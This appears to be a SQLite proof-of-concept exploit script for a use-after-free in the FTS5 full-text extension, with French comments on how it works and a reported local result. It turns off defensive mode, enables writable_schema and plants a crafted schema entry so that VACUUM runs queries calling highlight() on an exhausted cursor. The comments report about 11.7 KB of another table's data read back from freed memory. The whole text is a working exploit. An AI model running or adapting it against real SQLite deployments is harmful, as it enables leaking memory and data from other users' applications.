-- CVE-2026-152923 (UAF lecture, curseur "ORDER BY rank" epuise + highlight())
-- adapte au chemin VACUUM + SELECT smuggled en UNE seule requete.
--   * la 1re sous-requete (count sur carrier MATCH 'ping') avance le compteur
--     de lectures FTS5 (p->nRead) et les IDs de curseurs pour que la valeur
--     rendue par le plan SPECIAL '*reads' (colonne cachee = iSpecial = nRead)
--     egale l'ID du curseur rank epuise (fabrique par la 2e sous-requete) ;
--   * la 3e sous-requete appelle highlight(carrier, ...) sur ce curseur epuise.
-- Resultat local 3.54.0 (x86_64) : VACUUM rc=0 ; pwn.v =
--   "1|1|<hex du texte highlight>" ; highlight rend ~11.7 Ko (contenu de
--   target avec balises [beta]) au lieu de "ping pong". ASan : heap-use-after-free
--   READ of size 1 dans sqlite3Fts5PoslistNext64 (pile highlight <- fts5ApiCallback
--   <- ... <- execSql <- sqlite3RunVacuum).
-- Sans la sous-requete count (p=0) : erreur "no such cursor: 0".
-- Fragilite : l'alignement nRead == ID de curseur depend du cache de pages ;
-- a re-tester sur iOS (non fait ici).
.dbconfig defensive off
CREATE VIRTUAL TABLE target USING fts5(body);
CREATE VIRTUAL TABLE carrier USING fts5(body);
INSERT INTO target VALUES (replace(hex(zeroblob(1024)), '00', 'alpha beta '));
INSERT INTO carrier VALUES ('ping pong');
CREATE VIEW pwn AS SELECT 1 AS z;
PRAGMA writable_schema=ON;
INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','pwn','pwn',2,'CREATE TABLE IF NOT EXISTS pwn AS SELECT (SELECT count(*) FROM carrier WHERE carrier MATCH ''ping'') || ''|'' || (SELECT sum(rowid) FROM (SELECT rowid FROM target WHERE target MATCH ''alpha OR beta'' ORDER BY rank)) || ''|'' || hex(CAST((SELECT highlight(carrier,0,''['','']'') FROM carrier WHERE carrier MATCH ''*reads'') AS BLOB)) AS v');
